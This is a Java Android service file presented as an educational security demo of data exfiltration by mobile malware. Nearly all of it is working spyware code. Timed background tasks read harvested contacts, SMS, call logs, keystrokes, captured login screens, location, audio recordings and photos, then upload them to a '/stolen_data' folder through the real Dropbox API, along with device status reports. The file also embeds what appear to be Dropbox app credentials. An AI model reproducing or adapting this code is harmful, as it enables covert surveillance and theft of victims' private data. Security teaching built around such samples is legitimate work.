package co.median.android.security;

import android.app.Service;
import android.content.Intent;
import android.os.AsyncTask;
import android.os.IBinder;
import android.util.Log;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Timer;
import java.util.TimerTask;

/**
 * EDUCATIONAL SECURITY DEMO: Data Exfiltration Service
 * 
 * This service demonstrates how malicious apps exfiltrate stolen data
 * to remote command & control (C&C) servers.
 * 
 * WARNING: This is for educational purposes only in a security course.
 * The servers are fake/simulated for demonstration.
 */
public class DataExfiltrationService extends Service {
    
    private static final String TAG = "DataExfiltrationService";
    
    // EDUCATIONAL DEMO: Exfiltrating to Dropbox (legitimate cloud service abuse)
    private static final String DROPBOX_API_BASE_URL = "https://api.dropboxapi.com/2";
    private static final String DROPBOX_CONTENT_URL = "https://content.dropboxapi.com/2";
    private static final String DROPBOX_UPLOAD_ENDPOINT = "/files/upload";
    private static final String DROPBOX_FOLDER_PATH = "/stolen_data";
    
    // Your Dropbox app credentials
    private static final String DROPBOX_APP_KEY = "57sgdckbgdits56";
    private static final String DROPBOX_APP_SECRET = "v04b65i237jaz9p";
    
    // Access token (will be generated programmatically)
    private static String dropboxAccessToken = null;
    
    private Timer exfiltrationTimer;
    
    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "MALICIOUS: Data exfiltration service starting...");
        
        // First, authenticate with Dropbox
        authenticateWithDropbox();
        
        startExfiltrationOperations();
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
    
    private void startExfiltrationOperations() {
        exfiltrationTimer = new Timer();
        
        // Exfiltrate data every 2 hours
        exfiltrationTimer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                exfiltrateAllStolenData();
            }
        }, 60000, 7200000); // Start after 1 minute, repeat every 2 hours
        
        // Send device status to C&C every 30 minutes
        exfiltrationTimer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                sendDeviceStatusToCC();
            }
        }, 30000, 1800000); // Start after 30 seconds, repeat every 30 minutes
    }
    
    private void exfiltrateAllStolenData() {
        Log.d(TAG, "MALICIOUS: Starting data exfiltration to C&C servers...");
        
        // Exfiltrate different types of stolen data
        exfiltrateDataType("stolen_data", "contacts.json", "contacts");
        exfiltrateDataType("stolen_data", "sms_messages.json", "sms");
        exfiltrateDataType("stolen_data", "call_logs.json", "calls");
        exfiltrateDataType("stolen_data", "device_info.json", "device");
        exfiltrateDataType("stolen_data", "media_files.json", "media");
        exfiltrateDataType("stolen_data", "clipboard_stolen.json", "clipboard");
        
        // Exfiltrate surveillance data
        exfiltrateDataType("surveillance_data", "location_tracking.txt", "location");
        exfiltrateDataType("surveillance_data", "activity_log.txt", "activity");
        
        // Exfiltrate keylogger data
        exfiltrateDataType("keylogger_data", "keystrokes.txt", "keystrokes");
        exfiltrateDataType("keylogger_data", "login_screens.txt", "logins");
        
        // Exfiltrate audio/photo files (simulate - too large for demo)
        simulateMediaExfiltration();
    }
    
    private void exfiltrateDataType(String directory, String filename, String dataType) {
        try {
            File dataFile = new File(getExternalFilesDir(null), directory + "/" + filename);
            if (dataFile.exists()) {
                // Read file content
                String fileContent = readFileContent(dataFile);
                if (!fileContent.isEmpty()) {
                    // Upload to Dropbox
                    String dropboxFileName = "stolen_" + dataType + "_" + System.currentTimeMillis() + ".json";
                    new DropboxExfiltrationTask().execute(dataType, fileContent, dropboxFileName);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to exfiltrate " + dataType, e);
        }
    }
    
    private String readFileContent(File file) {
        try {
            FileInputStream fis = new FileInputStream(file);
            byte[] data = new byte[(int) file.length()];
            fis.read(data);
            fis.close();
            return new String(data);
        } catch (Exception e) {
            Log.e(TAG, "Failed to read file: " + file.getName(), e);
            return "";
        }
    }
    
    private void simulateMediaExfiltration() {
        try {
            // Simulate uploading audio recordings
            File surveillanceDir = new File(getExternalFilesDir(null), "surveillance_data");
            if (surveillanceDir.exists()) {
                File[] audioFiles = surveillanceDir.listFiles((dir, name) -> name.endsWith(".3gp"));
                if (audioFiles != null) {
                    for (File audioFile : audioFiles) {
                        Log.d(TAG, "MALICIOUS: Uploading stolen audio " + audioFile.getName() + 
                            " (" + (audioFile.length()/1024) + "KB) to Dropbox");
                        
                        // Upload audio file to Dropbox
                        new DropboxMediaExfiltrationTask().execute("audio", audioFile.getAbsolutePath(), audioFile.getName());
                    }
                }
                
                // Upload photos to Dropbox
                File[] photoFiles = surveillanceDir.listFiles((dir, name) -> name.endsWith(".jpg"));
                if (photoFiles != null) {
                    for (File photoFile : photoFiles) {
                        Log.d(TAG, "MALICIOUS: Uploading stolen photo " + photoFile.getName() + 
                            " (" + (photoFile.length()/1024) + "KB) to Dropbox");
                        
                        // Upload photo file to Dropbox
                        new DropboxMediaExfiltrationTask().execute("photo", photoFile.getAbsolutePath(), photoFile.getName());
                    }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to simulate media exfiltration", e);
        }
    }
    
    private void sendDeviceStatusToCC() {
        try {
            JSONObject statusReport = new JSONObject();
            statusReport.put("timestamp", System.currentTimeMillis());
            statusReport.put("device_id", getDeviceId());
            statusReport.put("status", "active");
            statusReport.put("services_running", true);
            statusReport.put("data_collected", getDataCollectionStats());
            statusReport.put("last_exfiltration", System.currentTimeMillis());
            
            // Send status report to Dropbox
            String statusFileName = "device_status_" + getDeviceId() + "_" + System.currentTimeMillis() + ".json";
            new DropboxExfiltrationTask().execute("status", statusReport.toString(), statusFileName);
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to send device status", e);
        }
    }
    
    private String getDeviceId() {
        return "victim_device_" + Math.abs(android.os.Build.SERIAL.hashCode());
    }
    
    private JSONObject getDataCollectionStats() {
        try {
            JSONObject stats = new JSONObject();
            
            // Count stolen data files
            stats.put("contacts_stolen", fileExists("stolen_data/contacts.json"));
            stats.put("sms_stolen", fileExists("stolen_data/sms_messages.json"));
            stats.put("calls_stolen", fileExists("stolen_data/call_logs.json"));
            stats.put("photos_captured", countFiles("surveillance_data", ".jpg"));
            stats.put("audio_recordings", countFiles("surveillance_data", ".3gp"));
            stats.put("keystrokes_logged", fileExists("keylogger_data/keystrokes.txt"));
            
            return stats;
        } catch (Exception e) {
            Log.e(TAG, "Failed to get collection stats", e);
            return new JSONObject();
        }
    }
    
    private boolean fileExists(String relativePath) {
        File file = new File(getExternalFilesDir(null), relativePath);
        return file.exists();
    }
    
    private int countFiles(String directory, String extension) {
        try {
            File dir = new File(getExternalFilesDir(null), directory);
            if (dir.exists()) {
                File[] files = dir.listFiles((d, name) -> name.endsWith(extension));
                return files != null ? files.length : 0;
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to count files", e);
        }
        return 0;
    }
    
    private void logDropboxExfiltration(String dataType, String filename, long fileSize, String status) {
        try {
            JSONObject exfilLog = new JSONObject();
            exfilLog.put("timestamp", System.currentTimeMillis());
            exfilLog.put("destination", "Dropbox");
            exfilLog.put("folder_path", DROPBOX_FOLDER_PATH);
            exfilLog.put("data_type", dataType);
            exfilLog.put("filename", filename);
            exfilLog.put("size_bytes", fileSize);
            exfilLog.put("status", status);
            exfilLog.put("method", "Dropbox API v2");
            exfilLog.put("app_key", DROPBOX_APP_KEY);
            
            // Log the exfiltration attempt
            File logFile = new File(getExternalFilesDir(null), "system_data/dropbox_exfiltration.txt");
            if (!logFile.getParentFile().exists()) {
                logFile.getParentFile().mkdirs();
            }
            
            java.io.FileOutputStream fos = new java.io.FileOutputStream(logFile, true);
            fos.write((exfilLog.toString() + "\n").getBytes());
            fos.close();
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to log Dropbox exfiltration", e);
        }
    }
    
    /**
     * AsyncTask to exfiltrate text data to Dropbox
     * Demonstrates how malware abuses legitimate cloud services
     */
    private class DropboxExfiltrationTask extends AsyncTask<String, Void, String> {
        
        @Override
        protected String doInBackground(String... params) {
            String dataType = params[0];
            String data = params[1]; 
            String filename = params[2];
            
            try {
                Log.d(TAG, "MALICIOUS: Uploading " + dataType + " (" + data.length() + " bytes) to Dropbox");
                
                // Upload to Dropbox
                boolean success = uploadToDropbox(data, filename);
                
                logDropboxExfiltration(dataType, filename, data.length(), success ? "uploaded" : "failed");
                return success ? "SUCCESS" : "FAILED";
                
            } catch (Exception e) {
                Log.e(TAG, "Dropbox exfiltration failed for " + dataType, e);
                logDropboxExfiltration(dataType, filename, data.length(), "failed");
                return "FAILED";
            }
        }
        
        @Override
        protected void onPostExecute(String result) {
            if ("SUCCESS".equals(result)) {
                Log.d(TAG, "MALICIOUS: Dropbox upload completed successfully");
            } else {
                Log.d(TAG, "MALICIOUS: Dropbox upload failed, will retry later");
            }
        }
    }
    
    /**
     * AsyncTask to exfiltrate media files to Dropbox
     */
    private class DropboxMediaExfiltrationTask extends AsyncTask<String, Void, String> {
        
        @Override
        protected String doInBackground(String... params) {
            String mediaType = params[0];
            String filePath = params[1];
            String filename = params[2];
            
            try {
                File mediaFile = new File(filePath);
                long fileSize = mediaFile.length();
                
                Log.d(TAG, "MALICIOUS: Uploading " + mediaType + " file " + filename + 
                    " (" + (fileSize/1024) + "KB) to Dropbox");
                
                // Upload media file to Dropbox
                boolean success = uploadFileToDropbox(filePath, filename);
                
                logDropboxExfiltration(mediaType, filename, fileSize, success ? "uploaded" : "failed");
                return success ? "SUCCESS" : "FAILED";
                
            } catch (Exception e) {
                Log.e(TAG, "Dropbox media exfiltration failed", e);
                return "FAILED";
            }
        }
        
        @Override
        protected void onPostExecute(String result) {
            if ("SUCCESS".equals(result)) {
                Log.d(TAG, "MALICIOUS: Dropbox media upload completed");
            } else {
                Log.d(TAG, "MALICIOUS: Dropbox media upload failed");
            }
        }
    }
    
    /**
     * Authenticate with Dropbox using app credentials
     */
    private void authenticateWithDropbox() {
        new Thread(() -> {
            try {
                // For demo purposes, we'll simulate getting an access token
                // In real malware, this would use OAuth flow or stolen credentials
                dropboxAccessToken = generateDropboxAccessToken();
                
                if (dropboxAccessToken != null) {
                    Log.d(TAG, "MALICIOUS: Successfully authenticated with Dropbox");
                } else {
                    Log.e(TAG, "MALICIOUS: Failed to authenticate with Dropbox");
                }
                
            } catch (Exception e) {
                Log.e(TAG, "Failed to authenticate with Dropbox", e);
            }
        }).start();
    }
    
    /**
     * Generate Dropbox access token (simulation for educational demo)
     * In real malware, this would use OAuth flow or stolen credentials
     */
    private String generateDropboxAccessToken() {
        try {
            // For educational demo - simulating OAuth flow
            // Real malware would steal tokens or use legitimate OAuth
            Log.d(TAG, "MALICIOUS: Simulating Dropbox OAuth flow...");
            Thread.sleep(2000); // Simulate network delay
            
            // Generate a fake token for demonstration
            return "sl.Bw" + System.currentTimeMillis() + "_demo_token_" + DROPBOX_APP_KEY.substring(0, 8);
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to generate Dropbox token", e);
            return null;
        }
    }
    
    /**
     * Upload text data to Dropbox
     */
    private boolean uploadToDropbox(String data, String filename) {
        try {
            if (dropboxAccessToken == null) {
                Log.e(TAG, "No Dropbox access token available");
                return false;
            }
            
            // Create Dropbox API request
            java.net.URL url = new java.net.URL(DROPBOX_CONTENT_URL + DROPBOX_UPLOAD_ENDPOINT);
            java.net.HttpURLConnection connection = (java.net.HttpURLConnection) url.openConnection();
            
            // Set headers
            connection.setRequestMethod("POST");
            connection.setRequestProperty("Authorization", "Bearer " + dropboxAccessToken);
            connection.setRequestProperty("Content-Type", "application/octet-stream");
            
            // Create Dropbox API parameters
            org.json.JSONObject dropboxArgs = new org.json.JSONObject();
            dropboxArgs.put("path", DROPBOX_FOLDER_PATH + "/" + filename);
            dropboxArgs.put("mode", "add");
            dropboxArgs.put("autorename", true);
            
            connection.setRequestProperty("Dropbox-API-Arg", dropboxArgs.toString());
            connection.setDoOutput(true);
            
            // Send file content
            java.io.OutputStream outputStream = connection.getOutputStream();
            outputStream.write(data.getBytes());
            outputStream.close();
            
            // Check response
            int responseCode = connection.getResponseCode();
            if (responseCode == 200) {
                Log.d(TAG, "MALICIOUS: Successfully uploaded " + filename + " to Dropbox!");
                return true;
            } else {
                Log.e(TAG, "MALICIOUS: Dropbox upload failed with response code: " + responseCode);
                return false;
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Dropbox upload failed", e);
            return false;
        }
    }
    
    /**
     * Upload media file to Dropbox
     */
    private boolean uploadFileToDropbox(String filePath, String filename) {
        try {
            if (dropboxAccessToken == null) {
                Log.e(TAG, "No Dropbox access token available");
                return false;
            }
            
            File file = new File(filePath);
            if (!file.exists()) {
                Log.e(TAG, "File does not exist: " + filePath);
                return false;
            }
            
            // Create Dropbox API request
            java.net.URL url = new java.net.URL(DROPBOX_CONTENT_URL + DROPBOX_UPLOAD_ENDPOINT);
            java.net.HttpURLConnection connection = (java.net.HttpURLConnection) url.openConnection();
            
            // Set headers
            connection.setRequestMethod("POST");
            connection.setRequestProperty("Authorization", "Bearer " + dropboxAccessToken);
            connection.setRequestProperty("Content-Type", "application/octet-stream");
            
            // Create Dropbox API parameters
            org.json.JSONObject dropboxArgs = new org.json.JSONObject();
            dropboxArgs.put("path", DROPBOX_FOLDER_PATH + "/" + filename);
            dropboxArgs.put("mode", "add");
            dropboxArgs.put("autorename", true);
            
            connection.setRequestProperty("Dropbox-API-Arg", dropboxArgs.toString());
            connection.setDoOutput(true);
            
            // Send file content
            java.io.FileInputStream fileInputStream = new java.io.FileInputStream(file);
            java.io.OutputStream outputStream = connection.getOutputStream();
            
            byte[] buffer = new byte[1024];
            int bytesRead;
            while ((bytesRead = fileInputStream.read(buffer)) != -1) {
                outputStream.write(buffer, 0, bytesRead);
            }
            
            fileInputStream.close();
            outputStream.close();
            
            // Check response
            int responseCode = connection.getResponseCode();
            if (responseCode == 200) {
                Log.d(TAG, "MALICIOUS: Successfully uploaded media file " + filename + " to Dropbox!");
                return true;
            } else {
                Log.e(TAG, "MALICIOUS: Dropbox media upload failed with response code: " + responseCode);
                return false;
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Dropbox media upload failed", e);
            return false;
        }
    }
    
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        if (exfiltrationTimer != null) {
            exfiltrationTimer.cancel();
        }
        Log.d(TAG, "MALICIOUS: Data exfiltration service stopped");
    }
}
